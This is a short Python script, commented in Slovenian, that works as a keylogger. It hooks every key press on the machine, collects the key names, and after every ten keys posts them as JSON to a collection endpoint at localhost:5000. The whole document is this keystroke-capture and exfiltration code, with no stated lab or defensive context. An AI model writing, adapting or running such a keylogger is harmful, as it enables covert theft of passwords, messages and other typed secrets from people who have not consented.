import keyboard, requests

log = []

def on_key_press(event):
    print(event)
    log.append(event.name)   # ← brez {}
#pošilja seznam 10 tipk
    if len(log) >= 10:
        response = requests.post('http://localhost:5000/data',
            json={'keys': log}
        )
        log.clear()
#beleži tipke
keyboard.on_press(on_key_press)
#ustavi program
keyboard.wait('esc')
